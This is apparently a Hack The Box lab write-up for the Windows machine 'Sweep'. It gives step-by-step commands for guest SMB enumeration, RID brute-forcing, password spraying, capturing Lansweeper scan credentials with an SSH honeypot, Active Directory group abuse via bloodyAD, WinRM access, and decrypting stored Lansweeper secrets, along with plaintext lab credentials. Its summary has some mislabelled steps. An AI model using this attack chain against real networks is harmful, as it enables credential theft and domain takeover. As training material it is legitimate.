# Sweep

> Imported from `/mnt/hgfs/CTF/HTB/Sweep.pdf`
> Category: `misc`

Sweep




Sweep
https://app.hackthebox.com/machines/Sweep




IP


  10.129.234.177


Domain/Host


  INVENTORY.sweep.vl sweep.vl


       About sweep

     Sweep is a medium difficulty Windows box that involves Active Directory and
     Lansweeper , a technology asset intelligence tool. The attacker abuses an enabled guest
     account to gain access to Lansweeper, which has Map Credentials configured, which are
     login/password combinations for accessing and scanning network assets remotely. The
     attacker deploys a honeypot SSH server to read the configured credentials. The
     compromised account is a member of the Lansweeper Discovery group, which has
     GenericAll ACL over the Lansweeper Admins group. Any account member of the
     Lansweeper Admins group has administrator privileges on the Lansweeper dashboard.
     The attacker creates and deploys a package on the Domain Controller to gain complete
     control.




Nmap Results




SMB Enumeration
We Generate /etc/hosts via Anonymous SMB

  nxc smb 10.129.234.177 -u '' -p '' --generate-hosts-file /etc/hosts


We Enumerate SMB Shares as Guest

  smbmap -H 10.129.234.177 -d 'sweep.vl' -u 'guest' -p ''


     we have 2 shares in addition to the standard shares
     Lansweeper$ 📂
     DefaultPackageShare$ 📂




We Access DefaultPackageShare Anonymously

  smbclient //10.129.234.177/DefaultPackageShare$ -N


     We have an Image and 3 .vbs Scripts on the Share DefaultPackageShare$ 📂




       Visual basic scripting edition script

        Wallpaper.vbs → Copies a file to a destination and sets it as the Windows desktop
        wallpaper by updating the registry and refreshing system parameters.
        CopyFile.vbs → Copies a file from source to destination, handling read-only files if
        necessary.
        CmpDesc.vbs → Reads the system’s serial number and model (or takes input) and sets it
        as the server description ( srvcomment ) in the registry.



We Enumerate RIDs as Guest

  nxc smb 10.129.234.177 -u guest -p '' --rid-brute




We Harvest Users via RID Brute

  nxc smb 10.129.234.177 -u guest -p '' --rid-brute | grep SidTypeUser | cut -d'\' -
  f2 | cut -d' ' -f1 > users.txt


We Spray Username=Password Pairs

  nxc smb 10.129.234.177 -u 'users.txt' -p 'users.txt' --continue-on-success --no-
  brute


     We got a Hit [+] sweep.vl\intern:intern ✅




We Enumerate SMB Shares as Intern (use the Founded Creds)

  smbmap -H 10.129.234.177 -d 'sweep.vl' -u 'intern' -p 'intern'




We Access Lansweeper$ Share

  smbclient -U sweep/intern '//inventory.sweep.vl/Lansweeper$'


       Important

     I grabbed everything and did a quick review for secrets or relevant data, though nothing
     significant was found




Lansweeper
We open http://inventory.sweep.vl:81 in our Browser
     We have a Lansweeper Instance


       Info

     Lansweeper – A network discovery and IT asset management tool that automatically
     detects all devices, collects inventory data (hardware, software, users, OS,
     configurations) , and provides a central web dashboard for administration. Common use
     cases include asset inventory, license management, security checks, and vulnerability
     management




The creds we found before working here also (intern:intern) 🔑




Many to look here 😳




We check scanning Options/scanning credentials




The scanning configuration already contains predefined credentials




We go to edit creds Funktion but whe not albe to see the creds




We got to Scanning Targets/Add Scanning Target
     http://inventory.sweep.vl:81/Scanning/ScanningMethods/




We use IP Range and insert our HTB VPN IP

       Important

      I configured SSH to run on port 2022, since HTB blocks port 22 over the player
      VPN . I also disabled all scheduled runs to execute it manually, and now it appears in the
     list.




Now it shows up on the list




The ‘Scan now’ button is present, but it doesn’t perform anything
meaningful yet. In the ‘ Scanning credentials ’ section, I select ‘Map
Credential,’ choose my IP range, and enable all credentials (with
only ‘Inventory Linux’ being relevant)




The credentials are now linked to the scan




Grab Creds with sshesame
       Info

     Sshesame is an SSH honeypot that emulates an SSH service and logs all
     authentication attempts and commands , allowing us to capture credentials and monitor
     activity



We Install Sshesame Honeypot

  apt install sshesame


     We use the config File https://github.com/jaksi/sshesame/blob/master/sshesame.yaml (we
     change filename in in sshesame.conf )


     wget -qO sshesame.conf https://github.com/jaksi/sshesame/raw/master/sshesame.yaml


sshesame.conf


  server:
    listen_address: 10.10.14.193:2022

    # Host private key files.
    # If unspecified, null or empty, an RSA, ECDSA and Ed25519 key will be generated
  and stored.
    host_keys: null

      # Fake internal services for handling direct-tcpip channels (`ssh -L`).
      # If unspecified or null, sensible defaults will be used.
      # If empty, no direct-tcpip channels will be accepted.
      tcpip_services:
        25: SMTP
        80: HTTP
        110: POP3
        587: SMTP
        8080: HTTP

  logging:
    # The log file to output activity logs to. Debug and error logs are still written
  to standard error.
    # If unspecified or null, activity logs are written to standard out.
    file: null

      # Make activity logs JSON-formatted instead of human readable.
      json: false

      # Include timestamps in the logs.
      timestamps: true

      # Log full raw details of all global requests, channels and channel requests.
      debug: false

      # Address to export and serve prometheus metrics on.
      # If unspecified or null, metrics are not served.
      metrics_address: null

    # When logging in JSON, log addresses as objects including the hostname and the
  port instead of strings.
    split_host_port: false (Remove this Line 37!!!)

  auth:
    # Allow clients to connect without authenticating.
    no_auth: false
      ...snipped


       Bug

     On Line 37 we need remove split_host_port: false ore else
     we got error
     line 37: field split_host_port not found in type main.loggingConfig




We Launch Sshesame with Config

  sshesame --config sshesame.conf




I trigger the scan with ‘Scan now,’ which adds it to the queue. After a
few minutes, traffic starts appearing in sshesame




The user svc_inventory_lnx successfully logged in using the
password 0|5m-U6?/uAX




We Validate the Creds

  nxc smb inventory.sweep.vl -u svc_inventory_lnx -p '0|5m-U6?/uAX'




Bloodhound Enumeartion
We collect domain data with BloodHound

  bloodhound-python -u 'svc_inventory_lnx' -p '0|5m-U6?/uAX' -d 'sweep.vl' -c All -ns
  10.129.234.177 --dns-tcp --zip


 svc_inventory_lnx is part of the Lansweeper Discovery group, and
this group has GenericAll permissions on Lansweeper Admins




The Lansweeper Admins group is a member of the Remote
Management Users group




User Flag
We add svc_inventory_lnx to the Lansweeper Admins group

  bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '0|5m-
  U6?/uAX' add groupMember "Lansweeper Admins" svc_inventory_lnx




We Gain WinRM Access as svc_inventory_lnx

  evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '0|5m-U6?/uAX'


We Read User Flag 🏁

  type c:\user.txt




PRIVESC
We Navigate to Lansweeper Directory

  cd 'C:\Program Files (x86)\Lansweeper'


We Read Lansweeper Web Config

  cat Website\web.config


     Its All Decrypt




       Info

     We found the web.config file, but all sensitive values were encrypted. After a quick
     Google search for “Lansweeper decrypt,” we came across SharpLansweeperDecrypt.
     Using this tool, we can extract the connection string and decrypt the stored credentials




We Clone SharpLansweeperDecrypt Repo

  git clone https://github.com/Yeeb1/SharpLansweeperDecrypt.git


We Navigate to Tasks (Write Access)

  cd C:\Windows\Tasks


We Upload LansweeperDecrypt.ps1 via Evil-WinRM

  upload LansweeperDecrypt.ps1




We Decrypt Lansweeper Credentials

  .\LansweeperDecrypt.ps1


     We got the PW of the svc_inventory_win Account ✅




svc_inventory_win is Member in the Administrators group




We Gain WinRM Access as svc_inventory_lnx

  evil-winrm -i inventory.sweep.vl -u svc_inventory_win -p '4^56!sK&}eA?'


We Read Root Flag

  type C:\Users\Administrator\Desktop\root.txt




       Info

     Summary of Exploitation
        Initial Recon: Performed Nmap scan → discovered Windows Server 2022 DC with
        Lansweeper exposed on ports 81/82.
        SMB Null Session: Guest account allowed enumeration of shares, retrieved .vbs scripts
        but no creds.
        RID Cycling: Enumerated valid domain usernames.
        Kerbrute: Found weak creds intern:intern .
        Lansweeper Access: Logged into Lansweeper web panel with intern account.
        Credential Interception: Configured Lansweeper to scan our IP → trapped SSH credentials
        using sshesame honeypot → captured creds for svc_inventory_lnx .
        Domain Enumeration: Used BloodHound/RustHound → found svc_inventory_lnx in
        Lansweeper Discovery group with GenericAll → Lansweeper Admins → Remote
        Management Users.
        Privilege Escalation Path 1 (Group Abuse): Added svc_inventory_lnx into Lansweeper
        Admins with BloodyAD → gained WinRM shell → user flag.
        Privilege Escalation Path 2 (Secrets Decryption): Located encrypted web.config + DB
        creds → used SharpLansweeperDecrypt to recover svc_inventory_win creds → member
        of Administrators → full compromise.
        Final Access: Obtained root.txt from Administrator desktop.




     ⚡ Short version: We abused SMB null sessions, weak creds, Lansweeper
     misconfiguration, credential interception, AD group misdelegation, and Lansweeper
     credential storage/deployment abuse to escalate from guest → intern → svc_inventory_lnx
     → SYSTEM.




                                                  1/1
